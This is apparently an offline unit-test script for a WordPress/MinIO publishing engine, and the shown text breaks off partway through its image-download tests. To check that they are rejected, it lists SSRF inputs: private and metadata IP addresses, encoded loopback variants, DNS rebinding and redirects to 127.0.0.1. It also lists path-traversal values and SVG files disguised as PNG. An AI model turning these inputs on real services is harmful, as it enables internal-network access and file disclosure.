#!/usr/bin/env node
/* test_publish_unit.mjs —— 发布引擎离线单测（零依赖、不触网、fake fetch/解析器）
 *
 * 覆盖（对应安全评审 F1/F2/F3/F4/F5/F6/F8/F9/F10/F11/F12/F13/F14 与图片管线/加密批）:
 *   - renderWpBlocks 列表缩进/跳级不再崩溃（levels [0,2] / [1,1] / [0,1,2] / 乱序跳级）
 *   - SSRF: IPv6/IPv4-mapped/ULA/链路本地/CGNAT 字面量、DNS 落点 fail-closed、
 *           公网 URL 302 → 127.0.0.1 逐跳复核拒绝
 *   - 本地图片根不含 process.cwd()（从秘密文件所在目录运行仍拒绝）
 *   - frontmatter 标量含逗号不再拆数组（categories/tags 仍拆）
 *   - MinIO SigV4: 请求路径 === canonicalUri（中文/空格/!'()* 前缀）、预签名 URL 结构
 *   - wpApiRequest POST/PUT 200 无 JSON 对象 → 抛错；GET 数组不受影响
 *   - wpFindPostByTitle per_page=100 + X-WP-TotalPages 翻页命中
 *   - loadPublishConfig: 坏 JSON/BOM/尾逗号 → null 不抛；minioPrefix 校验；加密迁移/解密失败分支
 *   - resolveImageBytes: SVG 魔数拒传（本地/远程/扩展名造假）、流式大小上限提前中止、
 *                       临时目录引用计数与零残留
 *   - collectImageRefs 排除 Markdown 链接上下文
 *   - 超时拆档 / 完整 sha256 key / UA 常量 / 图片落点路由
 * 用法: node scripts/test_publish_unit.mjs
 * 网络口径: 不触外网；第 16 节起用本机 127.0.0.1 回环 server 实测流式下载（allowPrivateImages 放开回环图源）
 */
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const { loadPublishConfig, publishConfigTemplate, encryptPublishConfig, decryptPublishConfig,
  minioObjectUrl, s3AuthorizationHeader, s3PresignedUrl, minioUploadIfAbsent,
  parseMdToAst, renderWpBlocks, extractFrontmatter, collectImageRefs, stripCodeForImages,
  resolveImageBytes, transferImagesToMinio, createImageTempStore, resolveImageTarget,
  imagesNeedRetry, wpApiRequest, wpFindPostByTitle, wpUploadMedia, isPrivateHost,
  assertPublicHttpUrl, fetchPublicUrl, looksLikeSvgOrXml, PUBLISH_UA,
  wpFetchCategories, PUBLISH_CATEGORIES_CACHE_FILE,
} = await import(pathToFileURL(path.join(ROOT, "wordpress_publish.mjs")).href);
// publish-limit/publish-categories: cmdPublish 编排层（含 limit 定额池与栏目拉取）在主文件里，
// 从构建产物导入（主文件有 argv 入口守卫，import 无副作用；Workspace/cmdPublish 均为具名导出）。
const { cmdPublish, Workspace } = await import(pathToFileURL(path.join(ROOT, "doubao_session_tool.mjs")).href);

const fails = [];
let n = 0;
const check = (name, cond, detail = "") => {
  n++;
  console.log(`  [${cond ? "OK" : "FAIL"}] ${name}${cond ? "" : " — " + detail}`);
  if (!cond) fails.push(name);
};

const PNG_B64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC";
const PNG_BYTES = Buffer.from(PNG_B64, "base64");
const SVG_TEXT = '<svg xmlns="http://www.w3.org/2000/svg"><circle r="1"/></svg>';

/** fake Response（可带 ReadableStream body；不计 headers 时返回 null） */
function fakeRes({ ok = true, status = 200, headers = {}, text = null, body = null, arrayBuffer = null } = {}) {
  const h = new Map(Object.entries(headers).map(([k, v]) => [k.toLowerCase(), v]));
  return {
    ok, status,
    headers: { get: (k) => (h.has(String(k).toLowerCase()) ? h.get(String(k).toLowerCase()) : null) },
    text: text === null ? async () => "" : text,
    ...(body ? { body } : {}),
    ...(arrayBuffer ? { arrayBuffer } : {}),
  };
}
function streamOf(chunks) {
  let i = 0;
  return new ReadableStream({
    pull(c) {
      if (i < chunks.length) c.enqueue(chunks[i++]);
      else c.close();
    },
  });
}

async function main() {
  /* ===== 1. renderWpBlocks 列表修复 ===== */
  const renderOf = (md) => renderWpBlocks(parseMdToAst(md), new Map());
  let html;
  try {
    html = renderOf("- a\n    - b\n"); // levels [0,2] —— 修前在子层取 undefined 崩
    check("列表跳级 [0,2]: 不抛且输出含嵌套 <ul>",
      html.includes("<ul class=\"wp-block-list\">") && html.includes("<li>a") && html.includes("b")
      && /<li>a[\s\S]*<ul[\s\S]*<li>b/.test(html), html.slice(0, 200));
  } catch (e) {
    check("列表跳级 [0,2]: 不抛且输出含嵌套 <ul>", false, String(e));
  }
  try {
    html = renderOf("   - a\n   - b\n"); // levels [1,1] —— 修前顶层首项即崩
    check("列表缩进 [1,1]: 不抛且两个条目都在（深层无前项提升为本层节点）",
      html.includes("<li>a</li>") && html.includes("<li>b</li>"), html.slice(0, 200));
  } catch (e) {
    check("列表缩进 [1,1]: 不抛且两个条目都在（深层无前项提升为本层节点）", false, String(e));
  }
  html = renderOf("- a\n  - b\n    - c\n"); // levels [0,1,2] —— 原本就不崩，不回退
  check("列表三级 [0,1,2]: 结构不回退（三层嵌套）",
    /<li>a[\s\S]*<li>b[\s\S]*<li>c[\s\S]*<\/ul>[\s\S]*<\/ul>/.test(html), html.slice(0, 300));
  html = renderOf("- a\n    - b\n  - c\n"); // levels [0,2,1] 乱序跳级
  check("列表乱序 [0,2,1]: 不抛且三个条目都在",
    html.includes("<li>a") && html.includes("<li>b") && html.includes("<li>c"), html.slice(0, 200));
  html = renderOf("1. one\n   1. two\n");
  check("有序列表: 顶层与子层均 <ol> + ordered 属性",
    html.includes('<!-- wp:list {"ordered":true} -->') && html.includes("<ol class=\"wp-block-list\">")
    && (html.match(/<ol class="wp-block-list">/g) || []).length === 2, html.slice(0, 300));
  check("classic 模式剥离块注释后无残留", !renderWpBlocks(parseMdToAst("- a\n  - b\n"), new Map(), { classic: true }).includes("<!-- wp:"));
  // 渲染层契约: 本地图片解析失败（越界/缺失/SVG）→ wp:image 整块丢弃，不产死链与路径泄露
  const dropHtml = renderWpBlocks(
    parseMdToAst("![秘密](../secret.txt)"),
    new Map([["../secret.txt", { error: "本地图片越界（拒绝工作区之外的文件）: ../secret.txt" }]]),
  );
  check("本地图片解析失败 → wp:image 整块丢弃（无死链、无内部路径）", !dropHtml.includes("<!-- wp:image -->") && !dropHtml.includes("secret.txt"), dropHtml.slice(0, 160));
  const keepHtml = renderWpBlocks(
    parseMdToAst("![远程](https://cdn.example/x.png)"),
    new Map([["https://cdn.example/x.png", { error: "下载失败 HTTP 503" }]]),
  );
  check("远程图片转存失败 → 保留原 URL 发布", keepHtml.includes('src="https://cdn.example/x.png"'), keepHtml.slice(0, 160));

  /* ===== 2. SSRF: isPrivateHost 字面量表 ===== */
  const priv = ["127.0.0.1", "10.1.2.3", "172.16.0.9", "172.31.255.1", "192.168.1.1", "169.254.169.254",
    "100.64.1.1", "100.127.255.254", "0.0.0.0", "0.1.2.3", "localhost", "a.localhost", "a.local", "svc.internal",
    "::1", "[::1]", "::", "[::ffff:127.0.0.1]", "[::ffff:7f00:1]", "[::ffff:c0a8:1]", "[fd00::1]", "[fc00::1]", "[fe80::1]",
    "::ffff:169.254.169.254", "::ffff:10.0.0.5", "[::7f00:1]"];
  const pub = ["8.8.8.8", "1.1.1.1", "172.32.0.1", "100.128.0.1", "example.com", "minio.cnesa.cn", "2606:4700::1111",
    "::ffff:aabb:ccdd"]; // mapped 到公网 IPv4 170.187.204.221 —— 字面量层放行（连接目标仍是公网语义）
  check("isPrivateHost 私网/本机全部为真", priv.every((h) => isPrivateHost(h)),
    priv.filter((h) => !isPrivateHost(h)).join(","));
  check("isPrivateHost 公网/普通域名全部为假", pub.every((h) => !isPrivateHost(h)),
    pub.filter((h) => isPrivateHost(h)).join(","));
  check("isPrivateHost 空串/伪字面量 fail-closed", isPrivateHost("") === true && isPrivateHost("999.1.1.1") === false);
  // IPv4 字面量变体（评审 F3 verify 项的单元级回归）: isPrivateHost 只认严格点分十进制 ——
  // 2130706433 / 0x7f.0.0.1 / 127.1 这类非标准写法在字面量层返回 false（isPrivateHost 不宣称
  // 对它们有识别能力，也就不宣称带来新的安全增益）；实际防线在调用点: WHATWG new URL() 把它们
  // 先归一化成点分十进制（127.0.0.1），下一节在 assertPublicHttpUrl 层实测兜底确实发生。
  check("isPrivateHost: IPv4 非标准变体（2130706433/0x7f.0.0.1/127.1/0177.0.0.1）字面量层不识别",
    isPrivateHost("2130706433") === false && isPrivateHost("0x7f.0.0.1") === false
    && isPrivateHost("127.1") === false && isPrivateHost("0177.0.0.1") === false,
    JSON.stringify([isPrivateHost("2130706433"), isPrivateHost("0x7f.0.0.1"), isPrivateHost("127.1"), isPrivateHost("0177.0.0.1")]));

  /* ===== 3. SSRF: DNS 落点 fail-closed ===== */
  const fakeResolver = async (host) => (host === "rebind.example" ? [{ address: "127.0.0.1", family: 4 }] : [{ address: "93.184.216.34", family: 4 }]);
  let threw = "";
  try { await assertPublicHttpUrl("http://rebind.example/x.png", { resolver: fakeResolver }); } catch (e) { threw = e.message; }
  check("DNS 落点为私网 → 拒绝（rebind 到 127.0.0.1）", threw.includes("私网/本机"), threw);
  let parsed = null;
  try { parsed = await assertPublicHttpUrl("http://public.example/x.png", { resolver: fakeResolver }); } catch (e) { threw = e.message; }
  check("DNS 落点公网 → 放行", !!parsed && parsed.hostname === "public.example", threw);
  threw = "";
  try { await assertPublicHttpUrl("http://nx.example/x.png", { resolver: async () => { const e = new Error("ENOTFOUND"); throw e; } }); } catch (e) { threw = e.message; }
  check("DNS 解析失败 → fail-closed 拒绝", threw.includes("fail-closed"), threw);
  threw = "";
  try { await assertPublicHttpUrl("http://public.example/x.png", { resolver: async () => [] }); } catch (e) { threw = e.message; }
  check("DNS 解析为空 → fail-closed 拒绝", threw.includes("fail-closed"), threw);

  /* ===== 3b. SSRF: IPv4 字面量变体经 URL 归一化在调用点拒绝（回环外无网络；DNS 被 isPrivateHost 先行短路） ===== */
  for (const v of ["2130706433", "0x7f.0.0.1", "127.1", "0177.0.0.1"]) {
    const norm = new URL(`http://${v}/x.png`).hostname; // WHATWG 归一化: 变体 → 127.0.0.1
    threw = "";
    try { await assertPublicHttpUrl(`http://${v}/x.png`); } catch (e) { threw = e.message; }
    check(`IPv4 变体 ${v}: URL 归一化为 ${norm} 后被出站校验拒绝`, norm === "127.0.0.1" && threw.includes("私网/本机"), `norm=${norm} err=${threw || "未抛"}`);
  }

  /* ===== 4. SSRF: 公网 URL 302 → 127.0.0.1（逐跳复核） ===== */
  let fetchCalls = 0;
  const offlineResolver = async (host) => (host === "public.example" || host === "cdn.example" ? [{ address: "93.184.216.34", family: 4 }] : []);
  const redirectFetch = async (url) => {
    fetchCalls++;
    if (fetchCalls === 1) return fakeRes({ status: 302, ok: false, headers: { location: "http://127.0.0.1:8080/secret.png" } });
    return fakeRes({ ok: true, text: async () => "LEAK" });
  };
  threw = "";
  fetchCalls = 0;
  try { await fetchPublicUrl("https://public.example/go.png", { fetchImpl: redirectFetch, resolver: offlineResolver }); } catch (e) { threw = e.message; }
  check("公网 URL 302 到 127.0.0.1 → 第二跳前拒绝", threw.includes("私网/本机") && fetchCalls === 1, `${threw} calls=${fetchCalls}`);
  const okChain = async (url) => {
    fetchCalls++;
    if (fetchCalls === 1) return fakeRes({ status: 302, ok: false, headers: { location: "/real.png" } });
    return fakeRes({ ok: true, status: 200 });
  };
  fetchCalls = 0;
  const resChain = await fetchPublicUrl("https://public.example/go.png", { fetchImpl: okChain, resolver: offlineResolver });
  check("同源相对 Location 正常跟随（两跳）", resChain.ok === true && fetchCalls === 2, `calls=${fetchCalls}`);
  fetchCalls = 0;
  const direct = await resolveImageBytes({ src: "https://public.example/go.png" }, { fetchImpl: redirectFetch, resolver: offlineResolver });
  check("resolveImageBytes 经重定向到私网 → error 且不产出 bytes", !!direct.error && direct.error.includes("私网/本机") && !direct.bytes, direct.error);

  /* ===== 5. 本地图片根去掉 process.cwd() ===== */
  const tmpWs = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_ws_"));
  const wsRoot = path.join(tmpWs, "workspace");
  fs.mkdirSync(wsRoot, { recursive: true });
  fs.writeFileSync(path.join(tmpWs, "secret.txt"), "TOP SECRET"); // 秘密文件在工作区之外
  fs.writeFileSync(path.join(wsRoot, "local.png"), PNG_BYTES);
  const oldCwd = process.cwd();
  process.chdir(tmpWs); // 从秘密文件所在目录运行 —— 修前 process.cwd() 兜底会把 ../secret.txt 放行
  try {
    const r1 = await resolveImageBytes({ src: "../secret.txt" }, { baseDirs: [wsRoot] });
    check("cwd 不再是可信根: 秘密文件被拒（越界）", !!r1.error && r1.error.includes("越界"), JSON.stringify(r1).slice(0, 160));
    const r2 = await resolveImageBytes({ src: "local.png" }, { baseDirs: [wsRoot] });
    check("工作区内本地图片仍可读", !!r2.bytes && r2.bytes.equals(PNG_BYTES) && r2.fileName === "local.png", JSON.stringify(r2).slice(0, 160));
    const r3 = await resolveImageBytes({ src: "../secret.txt" }, { baseDirs: [wsRoot], extraImageRoots: [tmpWs] });
    check("allowExtraImageRoots 显式白名单生效", !r3.error || !r3.error.includes("越界"), JSON.stringify(r3).slice(0, 160));
  } finally {
    process.chdir(oldCwd);
  }

  /* ===== 6. frontmatter 标量含逗号 ===== */
  const fm = extractFrontmatter("---\ntitle: 部署, 调参数\nslug: deploy-params, v2\nstatus: draft\ncategories: 技术, 部署\ntags: [a, b]\nexcerpt: 第一段, 第二段\n---\n\n# 旧标题\n正文");
  check("frontmatter: title 含逗号保持字符串", fm.meta.title === "部署, 调参数" && typeof fm.meta.title === "string", JSON.stringify(fm.meta.title));
  check("frontmatter: slug 含逗号保持字符串", fm.meta.slug === "deploy-params, v2" && typeof fm.meta.slug === "string", JSON.stringify(fm.meta.slug));
  check("frontmatter: status 保持字符串（数组曾使 includes 恒 false）", fm.meta.status === "draft" && typeof fm.meta.status === "string");
  check("frontmatter: categories/tags 仍拆数组", Array.isArray(fm.meta.categories) && fm.meta.categories.join() === "技术,部署" && Array.isArray(fm.meta.tags) && fm.meta.tags.join() === "a,b");
  check("frontmatter: excerpt 含逗号保持字符串", fm.meta.excerpt === "第一段, 第二段");
  check("frontmatter: 显式 [...] 形式任意键仍拆数组", (() => { const r = extractFrontmatter("---\nfoo: [x, y]\n---\nbody"); return Array.isArray(r.meta.foo) && r.meta.foo.join() === "x,y"; })());

  /* ===== 7. MinIO SigV4 双重编码修复 ===== */
  const cfgBase = {
    minioEndpoint: "https://minio.example.com",
    minioBucket: "developer",
    minioAccessKey: "AK",
    minioSecretKey: "SK",
  };
  for (const prefix of ["dev/202610/博客", "dev/my blog", "dev/a!b*c(d)", "dev/plain"]) {
    const cfg = { ...cfgBase, minioPrefix: prefix, minioPublicBase: `${cfgBase.minioEndpoint}/${cfgBase.minioBucket}` };
    const { url, publicUrl, canonicalUri } = minioObjectUrl(cfg, `${prefix}/x.png`);
    const pathname = new URL(url).pathname;
    check(`SigV4 路径一致（prefix="${prefix}"）: pathname === canonicalUri`, pathname === canonicalUri, `path=${pathname} canon=${canonicalUri}`);
    check(`SigV4 路径以 /${cfg.minioBucket}/ 开头（prefix="${prefix}"）`, pathname.startsWith(`/${cfg.minioBucket}/`), pathname);
    check(`公开直链仍为 encodeURIComponent 形式（prefix="${prefix}"）`, publicUrl.includes(encodeURIComponent("博客")) === prefix.includes("博客") || !prefix.includes("博客"), publicUrl);
  }
  const sig = s3AuthorizationHeader({
    method: "PUT", url: minioObjectUrl({ ...cfgBase, minioPrefix: "dev" }, "dev/202610/博客/x.png").url,
    pathAlreadyEncoded: true, payloadHash: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    accessKey: "AKIDEXAMPLE", secretKey: "wJalrXUtnFEMI/K7MDENG+bPxRfiCYEXAMPLEKEY", amzDate: "20261101T000000Z",
  });
  check("SigV4 签名结构（pathAlreadyEncoded）", /^AWS4-HMAC-SHA256 Credential=AKIDEXAMPLE\/20261101\/us-east-1\/s3\/aws4_request, SignedHeaders=host;x-amz-content-sha256;x-amz-date, Signature=[0-9a-f]{64}$/.test(sig), sig);
  const presign = s3PresignedUrl({
    url: minioObjectUrl({ ...cfgBase, minioPrefix: "dev" }, "dev/x.png").url,
    expiresInSec: 900, accessKey: "AK", secretKey: "SK", amzDate: "20261101T000000Z",
  });
  check("预签名 URL: X-Amz-Signature 64hex + X-Amz-Expires + 不需要 Authorization 头",
    /X-Amz-Signature=[0-9a-f]{64}/.test(presign) && presign.includes("X-Amz-Expires=900") && presign.includes("X-Amz-SignedHeaders=host"), presign);

  /* ===== 8. minioUploadIfAbsent（fake S3）===== */
  {
    const cfg = { ...cfgBase, minioPrefix: "dev/202610/博客", minioPublicBase: `${cfgBase.minioEndpoint}/${cfgBase.minioBucket}` };
    const calls = [];
    const uploadedUrls = new Set();
    const fakeS3 = async (url, opts = {}) => {
      calls.push({ url, method: opts.method });
      if (opts.method === "PUT") { uploadedUrls.add(url); return fakeRes({ ok: true, status: 200, text: async () => "" }); }
      return fakeRes({ ok: uploadedUrls.has(url), status: uploadedUrls.has(url) ? 200 : 404 });
    };
    const up = await minioUploadIfAbsent(cfg, "dev/202610/博客/ab.png", Buffer.from("hi"), "image/png", { fetchImpl: fakeS3 });
    const putUrl = calls.find((c) => c.method === "PUT")?.url || "";
    check("上传: PUT 请求路径与 canonicalUri 一致（含中文前缀）", putUrl && new URL(putUrl).pathname === minioObjectUrl(cfg, "dev/202610/博客/ab.png").canonicalUri, putUrl);
    check("上传: 探测 GET 与复核 GET 各一次且返回公开直链", calls.length === 3 && up.url === `${cfg.minioPublicBase}/${[...cfg.minioPrefix.split("/"), "ab.png"].map(encodeURIComponent).join("/")}`, JSON.stringify({ calls: calls.length, url: up.url }));
    // 私有桶: 跳过匿名探测/复核
    const calls2 = [];
    const fakeS3Priv = async (url, opts = {}) => { calls2.push(opts.method); return fakeRes({ ok: opts.method === "PUT", status: opts.method === "PUT" ? 200 : 403 }); };
    const cfgPriv = { ...cfg, minioPrivateBucket: true };
    const up2 = await minioUploadIfAbsent(cfgPriv, "dev/x.png", Buffer.from("hi"), "image/png", { fetchImpl: fakeS3Priv });
    check("私有桶: 只发 PUT，无匿名 GET", calls2.join(",") === "PUT" && up2.existed === false, calls2.join(","));
  }

  /* ===== 9. wpApiRequest: 200 非 JSON 吞成 {} → 抛错（仅 POST/PUT） ===== */
  {
    const cfg = { ...cfgBase, wpUrl: "https://wp.example", wpUser: "u", wpAppPassword: "p" };
    const badJson = async () => fakeRes({ ok: true, status: 200, text: async () => { throw new Error("x"); } });
    let threw = "";
    try { await wpApiRequest(cfg, "POST", "/wp-json/wp/v2/posts", { title: "t" }, { fetchImpl: badJson }); } catch (e) { threw = e.message; }
    check("POST 200 无 JSON 对象 → 抛错（不再吞成空对象）", threw.includes("响应异常") && threw.includes("HTTP 200"), threw);
    threw = "";
    try { await wpApiRequest(cfg, "PUT", "/wp-json/wp/v2/posts/1", { title: "t" }, { fetchImpl: badJson }); } catch (e) { threw = e.message; }
    check("PUT 200 无 JSON 对象 → 抛错", threw.includes("响应异常"), threw);
    const arrOk = await wpApiRequest(cfg, "GET", "/wp-json/wp/v2/posts?per_page=5", undefined, { fetchImpl: async () => fakeRes({ ok: true, text: async () => "[]" }) });
    check("GET 合法返回数组不受影响", Array.isArray(arrOk) && arrOk.length === 0);
    const uaProbe = async (url, opts = {}) => { throw new Error(`UA=${opts.headers["User-Agent"]}`); };
    threw = "";
    try { await wpApiRequest(cfg, "GET", "/x", undefined, { fetchImpl: uaProbe }); } catch (e) { threw = e.message; }
    check(`wpApiRequest 请求头带统一 UA（${PUBLISH_UA}）`, threw.includes(PUBLISH_UA), threw);
  }

  /* ===== 10. wpFindPostByTitle 翻页 ===== */
  {
    const cfg = { ...cfgBase, wpUrl: "https://wp.example", wpUser: "u", wpAppPassword: "p" };
    const posts = Array.from({ length: 25 }, (_, i) => ({ id: i + 1, title: { rendered: `文章 ${i + 1}` }, link: `https://wp.example/p${i + 1}` }));
    posts[22].title.rendered = "精确命中的标题";
    const fakeWp = async (url) => {
      const u = new URL(url);
      const per = Number(u.searchParams.get("per_page") || 10);
      const page = Number(u.searchParams.get("page") || 1);
      const slice = posts.slice((page - 1) * per, page * per);
      const totalPages = Math.ceil(posts.length / per);
      return fakeRes({ ok: true, headers: { "x-wp-totalpages": String(totalPages) }, text: async () => JSON.stringify(slice) });
    };
    const hit = await wpFindPostByTitle(cfg, "精确命中的标题", { fetchImpl: fakeWp, perPage: 10 });
    check("同题检索: 第 23 条标题在第 3 页命中（修前 per_page=20 且不分页漏检）", hit && hit.id === 23, JSON.stringify(hit));
    const miss = await wpFindPostByTitle(cfg, "不存在的标题", { fetchImpl: fakeWp, perPage: 10 });
    check("同题检索: 无命中返回 null", miss === null);
  }

  /* ===== 11. loadPublishConfig: 损坏/加密/prefix/超时档 ===== */
  {
    const ws = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_cfg_"));
    const baseCfg = { wpUrl: "https://wp.example", wpUser: "u", wpAppPassword: "unit-test-app-password abcd", minioEndpoint: "https://minio.example", minioBucket: "b", minioAccessKey: "ak", minioSecretKey: "unit-test-secret-key-0123456789" };
    for (const [name, content] of [["notjson", "not json"], ["trail", `{"a":1,}`], ["bom", "﻿{\"wpUrl\":\"https://wp.example\"}"]]) {
      fs.writeFileSync(path.join(ws, "publish.json"), content, "utf8");
      let threw = null;
      let r = null;
      try { r = loadPublishConfig(ws); } catch (e) { threw = e; }
      check(`坏 publish.json（${name}）→ 返回 null 不抛`, r === null && !threw, threw ? String(threw) : JSON.stringify(r));
      fs.rmSync(path.join(ws, "publish.json"), { force: true });
    }
    fs.writeFileSync(path.join(ws, "publish.json"), JSON.stringify(baseCfg), "utf8");
    const cfg0 = loadPublishConfig(ws);
    check("明文配置可读（迁移期兼容）", !!cfg0 && cfg0.wpUrl === baseCfg.wpUrl);
    // prefix 校验
    process.env.DOUBAO_MINIO_PREFIX = "../x";
    let threw = "";
    try { loadPublishConfig(ws); } catch (e) { threw = e.message; }
    check("minioPrefix '../x' → 明确报错", threw.includes("minioPrefix"), threw);
    process.env.DOUBAO_MINIO_PREFIX = "a//b";
    threw = "";
    try { loadPublishConfig(ws); } catch (e) { threw = e.message; }
    check("minioPrefix 'a//b' → 明确报错（空段）", threw.includes("minioPrefix"), threw);
    process.env.DOUBAO_MINIO_PREFIX = "/etc/";
    const cfg1 = loadPublishConfig(ws);
    check("minioPrefix '/etc/' → 归一化为 etc", cfg1 && cfg1.minioPrefix === "etc", cfg1 && cfg1.minioPrefix);
    delete process.env.DOUBAO_MINIO_PREFIX;
    fs.rmSync(path.join(ws, "publish.json"), { force: true });
    fs.writeFileSync(path.join(ws, "publish.json"), JSON.stringify({ ...baseCfg, minioPrefix: "" }), "utf8");
    check("minioPrefix 空 → 回退默认 dev/202610/blog", loadPublishConfig(ws)?.minioPrefix === "dev/202610/blog");
    fs.rmSync(path.join(ws, "publish.json"), { force: true });
    // 超时拆档
    fs.writeFileSync(path.join(ws, "publish.json"), JSON.stringify(baseCfg), "utf8");
    const cfg2 = loadPublishConfig(ws);
    check("超时拆档默认值（PUT 180s ≥ GET 60s，响应体读取单独 60s）", cfg2.fetchTimeoutMs === 60_000 && cfg2.fetchTimeoutPutMs === 180_000 && cfg2.bodyReadTimeoutMs === 60_000, JSON.stringify({ g: cfg2.fetchTimeoutMs, p: cfg2.fetchTimeoutPutMs }));
    fs.writeFileSync(path.join(ws, "publish.json"), JSON.stringify({ ...baseCfg, fetchTimeoutMs: 5000, fetchTimeoutPutMs: 7000 }), "utf8");
    const cfg3 = loadPublishConfig(ws);
    check("超时档可用 publish.json 覆盖", cfg3.fetchTimeoutMs === 5000 && cfg3.fetchTimeoutPutMs === 7000);
    fs.rmSync(path.join(ws, "publish.json"), { force: true });
    // 加密迁移 + 解密失败分支
    fs.writeFileSync(path.join(ws, "publish.json"), JSON.stringify(baseCfg), "utf8");
    process.env.DOUBAO_PUBLISH_MASTER_KEY = "correct horse battery staple";
    const cfg4 = loadPublishConfig(ws);
    const encPath = path.join(ws, "publish.json.enc");
    const encOnDisk = fs.existsSync(encPath) ? fs.readFileSync(encPath, "utf8") : "";
    check("设主口令 → 自动迁移为加密文件且明文删除", !!cfg4 && fs.existsSync(encPath) && !fs.existsSync(path.join(ws, "publish.json")));
    check("磁盘上 grep 不到明文密钥", (() => {
      // base64 文本与解码后的字节都不含明文凭据片段（短子串会误命中，用长标记 + 完整密钥值）
      const dec = Buffer.from(encOnDisk.replace(/\s+/g, ""), "base64");
      return !!encOnDisk
        && !dec.includes(Buffer.from('"minioSecretKey"')) && !dec.includes(Buffer.from(baseCfg.minioSecretKey))
        && !dec.includes(Buffer.from(baseCfg.wpAppPassword))
        && !encOnDisk.includes("wpAppPassword") && !encOnDisk.includes(baseCfg.wpUrl);
    })());
    check("解密往返一致（同一口令读回同配置）", (() => {
      process.env.DOUBAO_PUBLISH_MASTER_KEY = "correct horse battery staple";
      const c = loadPublishConfig(ws);
      return !!c && c.wpUrl === baseCfg.wpUrl && c.minioSecretKey === baseCfg.minioSecretKey;
    })());
    process.env.DOUBAO_PUBLISH_MASTER_KEY = "wrong-key";
    check("主口令错误 → 返回 null（不回退读明文，明文已删也无从回退）", loadPublishConfig(ws) === null);
    delete process.env.DOUBAO_PUBLISH_MASTER_KEY;
    check("未设主口令但有 .enc → 返回 null 并提示", loadPublishConfig(ws) === null);
    // 加密单元: 随机 IV
    const e1 = encryptPublishConfig(baseCfg, "k1");
    const e2 = encryptPublishConfig(baseCfg, "k1");
    check("加密: 同明文同口令两次密文不同（随机盐/IV）", e1 !== e2 && decryptPublishConfig(e1, "k1").wpUrl === baseCfg.wpUrl && decryptPublishConfig(e2, "k1").wpUrl === baseCfg.wpUrl);
    let decThrew = "";
    try { decryptPublishConfig(e1, "k2"); } catch (e) { decThrew = e.message; }
    check("加密: 错误口令解密抛错（GCM tag 校验）", decThrew.length > 0, decThrew);
    fs.rmSync(ws, { recursive: true, force: true });
  }

  /* ===== 12. resolveImageBytes: SVG 魔数 + 流式大小上限 ===== */
  {
    const ws = fs.mkdtempSync(path.join(os.tmpdir(), "pub_unit_img_"));
    fs.writeFileSync(path.join(ws, "a.svg"), SVG_TEXT);
    fs.writeFileSync(path.join(ws, "b.png"), SVG_TEXT); // 扩展名造假
    fs.writeFileSync(path.join(ws, "c.png"), PNG_BYTES);
    let r = await resolveImageBytes({ src: "a.svg" }, { baseDirs: [ws] });
    check("本地 .svg → 拒传", !!r.error && r.error.includes("SVG") && !r.bytes, JSON.stringify(r).slice(0, 120));
    r = await resolveImageBytes({ src: "b.png" }, { baseDirs: [ws] });
    check("本地扩展名 .png 内容实为 SVG → 魔数嗅探拒传", !!r.error && r.error.includes("SVG"), JSON.stringify(r).slice(0, 120));
    r = await resolveImageBytes({ src: "c.png" }, { baseDirs: [ws] });
    check("正常 png 不受影响", !!r.bytes && r.bytes.equals(PNG_BYTES) && r.contentType === "image/png", JSON.stringify(r).slice(0, 120));
    // 远程: Content-Type 缺失 + SVG 内容；Content-Type 撒谎（离线沙箱无 DNS，注入 fake resolver）
    const fakeFetchSvg = async () => fakeRes({ ok: true, headers: { "content-type": "image/png" }, body: streamOf([Buffer.from(SVG_TEXT)]) });
    r = await resolveImageBytes({ src: "https://cdn.example/x.png" }, { fetchImpl: fakeFetchSvg, resolver: offlineResolver });
    check("远程 CT 撒谎（image/png 实为 SVG）→ 魔数拒传", !!r.error && r.error.includes("SVG"), JSON.stringify(r).slice(0, 120));
    const fakeFetchNoCt = async () => fakeRes({ ok: true, headers: {}, body: streamOf([Buffer.from(SVG_TEXT)]) });
    r = await resolveImageBytes({ src: "https://cdn.example/x" }, { fetchImpl: fakeFetchNoCt, resolver: offlineResolver });
    check("远程 CT 缺失 + SVG 内容 → 魔数拒传", !!r.error && r.error.includes("SVG"), JSON.stringify(r).slice(0, 120));
    check("looksLikeSvgOrXml: svg 命中 / png 不命中 / xml 头命中", looksLikeSvgOrXml(Buffer.from(SVG_TEXT)) && !looksLikeSvgOrXml(PNG_BYTES) && looksLikeSvgOrXml(Buffer.from("<?xml version=\"1.0\"?><html/>")));
    // 流式大小上限: 4KB × 8 = 32KB，上限 1024 → 第 1 块后中止（不再全量入内存）
    const chunk = Buffer.alloc(4096, 7);
    let served = 0;
    const oversizedBody = new ReadableStream({
      pull(c) {
        if (served < 8) { served++; c.enqueue(chunk); } else c.close();
      },
    });
    const fakeFetchBig = async () => fakeRes({ ok: true, headers: { "content-type": "image/png" }, body: oversizedBody });
    r = await resolveImageBytes({ src: "https://cdn.example/big.png" }, { fetchImpl: fakeFetchBig, imageMaxBytes: 1024, resolver: offlineResolver });
    check("流式大小上限: 超限立即报错且不产出 key", !!r.error && r.error.includes("图片超过大小上限") && !r.bytes, JSON.stringify(r).slice(0, 120));
    check("流式大小上限: 首块即断（流内部预取至多 1 块，8 块远未读完）", served >= 1 && served <= 2, `served=${served}`);
    // 正常流式下载
    const fakeFetchOk = async () => fakeRes({ ok: true, headers: { "content-type": "image/png" }, body: streamOf([PNG_BYTES.subarray(0, 30), PNG_BYTES.subarray(30)]) });
    r = await resolveImageBytes({ src: "https://cdn.example/ok.png" }, { fetchImpl: fakeFetchOk, resolver: offlineResolver });
    check("流式下载: 分块拼回完整字节", !!r.bytes && r.bytes.equals(PNG_BYTES));
    // 响应体读取阶段单独超时（用极短超时 + 永不完成的流）
    const neverBody = new ReadableStream({ pull() { /* 永不 enqueue */ } });
    const fakeFetchHang = async () => fakeRes({ ok: true, headers: { "content-type": "image/png" }, body: neverBody });
    const t0 = Date.now();
